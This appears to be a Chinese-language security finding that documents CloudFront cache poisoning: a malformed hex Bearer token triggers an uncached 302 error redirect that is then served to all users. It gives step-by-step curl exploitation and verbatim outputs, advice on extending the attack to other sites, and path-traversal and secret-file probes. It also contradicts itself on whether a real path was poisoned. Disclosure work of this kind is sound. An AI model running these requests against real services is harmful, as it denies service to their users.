# CloudFront 缓存投毒：畸形 Bearer → 无 Cache-Control 的 302 被边缘缓存

## 一句话结论
向 CloudFront 后的 ASP.NET API 发一个**未认证 GET**，在 `Authorization` 头里放 `Bearer <偶数长度纯 hex>`，应用抛异常返回 `302 → /error/500?aspxerrorpath=<原路径>`，且该响应**不带任何 Cache-Control / Expires**；CloudFront 按默认 TTL 缓存这条 302，之后所有访问同一 URL 的匿名用户和**合法登录用户**都命中 `x-cache: Hit` 收到 302。单次请求即可持久污染任意 API URL，且缓存键不含 Authorization（带 token 与匿名读的是同一条目）。

该机理已在**两条互相独立的 CloudFront 分发**上分别实测成立；但缓存键含 Host，**投毒不跨分发**（见文末「附：第二个独立分发实例与跨分发边界」）。

## 前置条件
- 目标经 CloudFront 分发：响应带 `x-cache: Miss|Hit from cloudfront`。
- 后端 ASP.NET（错误跳转形如 `/error/500?aspxerrorpath=<path>`）。
- 认证过滤器对 `Bearer <偶数长度纯 hex>` 会抛未捕获异常（判据见下）。
- 零凭据：不需要账号、Cookie、也不需要有效 token。
- 必须有一个**此前从未被请求过**的缓存键（唯一路径或唯一 `cb=` 查询串）。

## 触发条件精确画像（决定暴露面大小）
在同一个全新唯一 URL 上逐个换 `Authorization` 取值：

| 取值 | 结果 |
|---|---|
| `Bearer <8 位 hex>` | 302 投毒成功 |
| `Bearer <16 位 hex>` | 302 投毒成功 |
| `Bearer <32 位 hex>` | 302 投毒成功 |
| `Bearer <288 位 hex>` | 302 投毒成功 |
| `Bearer <32 位大写 HEX>` | 302 投毒成功 |
| `Bearer <63 位 hex>`（奇数长度） | 200，不触发 |
| `Bearer <65 位 hex>`（奇数长度） | 200，不触发 |
| `Bearer <32 位非 hex 字样>` | 200，不触发 |
| `Bearer <16 位 hex 混字母>` | 200，不触发 |
| 裸 hex（无 `Bearer ` 前缀） | 200，不触发 |

即判据 = **`Bearer ` 后为纯 hex 且长度为偶数**（8/16/32/288…），是认证过滤器把 token 当 hex 解码后抛异常的确定性路径。

## 复现步骤
全程 `curl -sS -k --noproxy '*'` 直连（平台 mitm 代理对本类域常 TLS 握手异常，会产生 000/假阴性），串行 ≥1s。
**铁律：每次测试都用唯一的 `cb=<rand>` 查询串或一个从未被请求过的唯一路径隔离缓存条目，不要把投毒写到生产 canonical 路径上。**

```bash
H='https://<HOST>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
```

### 0) 缓存层指纹
```bash
curl -sS -k --noproxy '*' -A "$UA" -D - -o /dev/null \
  "$H/api/v1/<any>?cb=probe$RANDOM$RANDOM"
# 期望：x-cache: Miss from cloudfront（否则目标不是 CloudFront，本手法不适用）
```

### 1) 投毒写入（仅 1 发，未认证）
```bash
U="$H/api/v1/home?cb=fin$RANDOM$RANDOM"
curl -sS -k --noproxy '*' -A "$UA" -D - -o /dev/null \
  -H "Authorization: Bearer AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA" "$U"
```
期望回显（逐字）：
```
HTTP/2 302
location: /error/500?aspxerrorpath=/api/v1/home
content-length: 154
x-cache: Miss from cloudfront
```
**关键判据：该 302 响应里没有 `cache-control`，也没有 `expires`**（同站正常业务响应都带 `cache-control: no-cache`）。

### 2) 匿名受害者读到投毒条目
```bash
curl -sS -k --noproxy '*' -A "$UA" -D - -o /dev/null "$U"
# 期望：HTTP/2 302 | 同一 location | 154B | x-cache: Hit from cloudfront
# 该 URL 未被投毒时应为 200 | content-length 2379（业务 JSON）
```

### 3) 合法登录用户同样中招（证明缓存键不含 Authorization）
```bash
curl -sS -k --noproxy '*' -A "$UA" -D - -o /dev/null \
  -H "Authorization: Bearer <自有账号的合法 token>" "$U"
# 期望：仍 302 | x-cache: Hit from cloudfront
# 对照：同一 token + 全新未投毒 URL 应 200
```

### 4) 受害者旁路尝试（全部应失败）
```bash
for h in 'Cache-Control: no-cache' 'Cache-Control: no-store' 'Cache-Control: max-age=0' 'Pragma: no-cache'; do
  curl -sS -k --noproxy '*' -A "$UA" -D - -o /dev/null -H "$h" "$U" | head -3
done
# 期望：全部 302 + x-cache: Hit（若有任一头拿回 200，则本漏洞不成立/不可利用）
# 附：POST 同一 URL → 405（缓存只作用于 GET），随后再 GET 仍 302 Hit
```

### 5) 持久性采样
同一投毒 URL 在 t+1/3/6/11/21/41/71/121s 连续 GET，全部 `x-cache: Hit`，`age` 由 2 递增到 57，说明条目在 CDN 内持续存活而非瞬时。
长寿命样本：另一条 canonical 路径被写入后，90 分钟复测仍 `302 | Hit | age=3391`（≈56.5 分钟），过期后恢复 401/200 正常。

### 6) 阴性对照（必做，否则容易把「全站 302」误判成本漏洞）
```bash
curl -sS -k --noproxy '*' -A "$UA" -D - -o /dev/null "$H/api/v1/home?cb=ctl$RANDOM$RANDOM"
# 期望：200 | content-length 2379 | x-cache: Miss  ← 不带 Authorization
curl -sS -k --noproxy '*' -D - -o /dev/null "$H/_nuxt/js/runtime.<hash>.js"
# 期望：200 | Hit | age=12710（静态资源正常缓存，未被投毒）
curl -sS -k --noproxy '*' -D - -o /dev/null "$H/_nuxt/js/<rand>fake.js"
# 期望：404（Error from cloudfront）—— 说明不是「所有请求都被改写」
```

## 判据汇总（四条全中才成立）
1. 带 `Bearer <偶数字符纯 hex>` 的未认证 GET 返回 302 → `/error/500?aspxerrorpath=<原路径>`，且该 302 **无 Cache-Control/Expires**；
2. 同一 URL 的下一次匿名请求 `x-cache: Hit` 且响应体/状态码与第 1 步一致（缓存回放，不是每次都动态 302）；
3. 同一 URL 带**合法 token** 仍命中同一投毒条目（缓存键不含 Authorization）；
4. 受害者加 `no-cache`/`no-store`/`max-age=0` 任一仍回投毒响应；同时全新未投毒 URL 为 200（阴性对照）。

## 失败/假阴性常见原因
- **走了代理**：平台 mitm 代理对这类域 TLS 握手异常，得到 000 或被改写响应 → 必须 `--noproxy '*'`。
- **没带唯一 cb / 不是全新路径**：读到的是之前别人的缓存条目，或验证完发现自己污染了生产路径。首个响应必须来自源站（`x-cache: Miss`）。
- **长度是奇数或含非 hex 字符**：不触发异常，直接 200（例如 63/65 位 hex）。
- **目标不是 CloudFront**：没有 `x-cache` 头，或 `x-cache` 恒为 Miss（说明边缘不缓存该响应）→ 本条不适用。
- **分支/别名域干扰**：同后端的分支域（Amplify 等）同样返回 302，但其下一次匿名请求即 `Miss` 并回 200 —— 若你在那种域上测，会误判为「不成立」。**必须区分「应用层抛 302」与「缓存层把 302 存住」**，本漏洞的放大器是缓存层，只在稳定 Hit 的信道上成立。
- **应用侧已加 Cache-Control**：若某个 302/错误页带了 `no-cache/no-store`，该条路径不可投毒，换路径。
- **拿一条分发的成功去推兄弟分发**：缓存键含 Host，跨分发不生效（见文末），必须在目标分发上单独验证。

## 影响与定级依据
1. 零凭据、单次 GET 即可把任意 API URL 变成「全员 302 跳错误页」，条目在 CDN 内持久（实测 ≥57s 稳定 Hit，另一实例 3391s 仍在）；
2. 缓存键不含 Authorization → 受害者包含已登录用户，前端拿不到业务 JSON，命中 URL 的核心功能全域不可用；
3. 受害者无法通过 no-cache/no-store/max-age=0 自救，只能等 TTL 过期；
4. 与「`/error/500?aspxerrorpath=` 自定义错误页处理器自身也抛异常」的既有缺陷叠加，跳转目标本身就是 500 页。
定级 high 而非 critical：只改变状态码与跳转，不泄露他人数据、不写入业务状态，也不见该 302 携带可被反射的第三方内容。

## 证伪条件
以下任一成立即推翻结论：
- 带 hex Bearer 的请求返回 200（不抛 302）；
- 该 302 在后续匿名/带 token 请求中 `x-cache` 恒为 `Miss` 且响应回到 200；
- 受害者加 `Cache-Control: no-cache` 即可拿回 200。
本条实测四项均反向。

## 横向复用（同族面怎么扩）
- 根因是「**响应缺 Cache-Control**」，不是「Bearer 畸形」本身。可枚举全部缺 CC 的响应做同类投毒普查：错误页、重定向、405/404 页、框架默认异常页。
- 在 CloudFront + ASP.NET 站点上，先找所有会 `302 → /error/<code>?aspxerrorpath=` 的触发点（畸形头、越界参数、类型不匹配），再逐条确认响应头是否缺 CC 且被 `x-cache: Hit`。
- 判活顺序永远是：**Miss 基线 → 写入 → 匿名回读 Hit → 带合法 token 回读 Hit → 旁路失败 → 阴性对照**，缺一步都可能把噪声当结论。
- 多品牌站群：先 `nslookup` 把每个域名归到具体的 `d*.cloudfront.net` 分发，再逐分发验证（缓存不跨分发，见下节）。

## 附：第二个独立分发实例与「跨分发不成立」边界（合并自 finding 4089，2026-11-13 实测）

同一后端栈（CloudFront + ASP.NET `aspxerrorpath` 错误跳转）在**另一条独立 CloudFront 分发**上的品牌站重复成立，说明这是栈级缺陷而非单站偶发。本节同时给出一条必须记住的**阴性边界**：缓存键含 Host，投毒**不会**从一个分发扩散到另一个分发。

### A. 分发归属先确认（决定影响面）
```bash
nslookup www.<brand-a>.com   # → d3xxxxxxxxxxxx.cloudfront.net
nslookup www.<brand-b>.com   # → d2yyyyyyyyyyyy.cloudfront.net
```
两域 CNAME 到不同 `d*.cloudfront.net` ⇒ 两条独立分发，缓存互不相通（C 节实测）。

### B. 复现（与正文同法，只换 HOST；本例用 16 字节偶数长度 hex）
```bash
H='https://www.<brand-a>.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
K="/api/v1/zz<rand>p<rand>"     # 必须是从未被请求过的唯一路径

# ① 基线：确认业务可达（该实例为 200 | 10809B | X-Cache: Miss | Cache-Control: no-cache）
curl -sS -k --noproxy '*' -A "$UA" -D - -o /dev/null "$H/api/v1/config?cb=z<rand>"

# ② 投毒写入（1 发）
curl -sS -k --noproxy '*' -A "$UA" -D - -o /dev/null \
  -H "Authorization: Bearer <16 字节纯 hex，偶数长度，如 9aef27…cd0>" "$H$K"
```
期望回显（该实例逐字）：
```
HTTP/1.1 302 Moved Temporarily
Content-Length: 173
Location: /error/500?aspxerrorpath=/api/v1/zz<rand>p<rand>
X-Cache: Miss from cloudfront
X-Amz-Cf-Pop: FRA60-P12
```
响应头只有 Content-Type / Content-Length / Connection / Date / Location / X-Cache / Via / X-Amz-Cf-* / X-Amz-Cf-Pop —— **无 Cache-Control、无 Expires、无 Pragma** ← 判据成立。

```bash
# ③ 匿名回读 3 次（间隔 ≥1.2s）
curl -sS -k --noproxy '*' -A "$UA" -D - -o /dev/null "$H$K"
#   → 302 | X-Cache: Hit from cloudfront | Age: 6 → 8 → 10 | body sha256 恒 74844c49a16ad132…

# ④ 合法登录用户回读（证明缓存键不含 Authorization）
curl -sS -k --noproxy '*' -A "$UA" -D - -o /dev/null \
  -H "Authorization: Bearer <自有账号合法 token，288 字符>" "$H$K"
#   → 仍 302 | X-Cache: Hit | Age: 80 → 87 | 同 sha

# ⑤ 受害者旁路（应失败）
curl -sS -k --noproxy '*' -A "$UA" -D - -o /dev/null \
  -H 'Cache-Control: no-cache' -H 'Pragma: no-cache' "$H$K"
#   → 仍 302 | X-Cache: Hit | Age: 87
```

### C. 跨分发边界（阴性，必须与正向结论分开读）
在 brand-a 投毒 key1 后，立刻用**同一 key1** 请求 brand-b：
```bash
curl -sS -k --noproxy '*' -A "$UA" -D - -o /dev/null "https://www.<brand-b>.com/api/v1/zz<rand>p<rand>"
#   → 404 | 125B | Cache-Control: no-cache | X-Cache: Error from cloudfront
#     响应体回显 http://www.<brand-b>.org/... 而非 302
```
反向亦同（先在 brand-b 投毒得到 302+Hit|Age 2，brand-a 读同键 → 404 | 129B | X-Cache: Error）。
⇒ **CloudFront 缓存键含 Host/分发**，两分发缓存层彼此独立；不要把「一个品牌站投毒成功」推成「同栈兄弟站也被这条投毒影响」。要覆盖第二个品牌，必须在**它自己的分发上重新投毒**。

### D. 阴性对照（同批）
```bash
curl -sS -k --noproxy '*' -A "$UA" -D - -o /dev/null "$H/api/v1/zz<rand>base<rand>"
#   → 404 | 129B | Cache-Control: no-cache | X-Cache: Error from cloudfront
#     响应体 sha256 恒 ddef81338da05ec8…（重复 2 次一致）← 未投毒路径不入缓存
```

### E. 同栈兄弟站的 WAF 前哨（同批阴性）
两条分发对 `/.ENV`、`/web.config`、`/api/v1/config?x=../../web.config`、`?x=%2e%2e%2f..%2fweb.config`、`/<rand>waf/../../web.config` 全部返回 `403 | 919B`，7 份拦截页把 RequestID/Time/长 hex 归一化后 sha 一致 ⇒ 没有「更弱的前置」可利用，投毒面就是主径。

## 流量与复现备注
- 全程 `--noproxy '*'` 直连；平台流量库对本类域可能无记录（本轮 host 查询无匹配），因此以状态码/长度/响应头/body sha256 前缀作为可逐字复现的判据。
- 所有投毒对象均为自建唯一路径，未对任何真实业务路径投毒；真实路径的影响按「原语对 /api/v1/* 通用」的机理推断。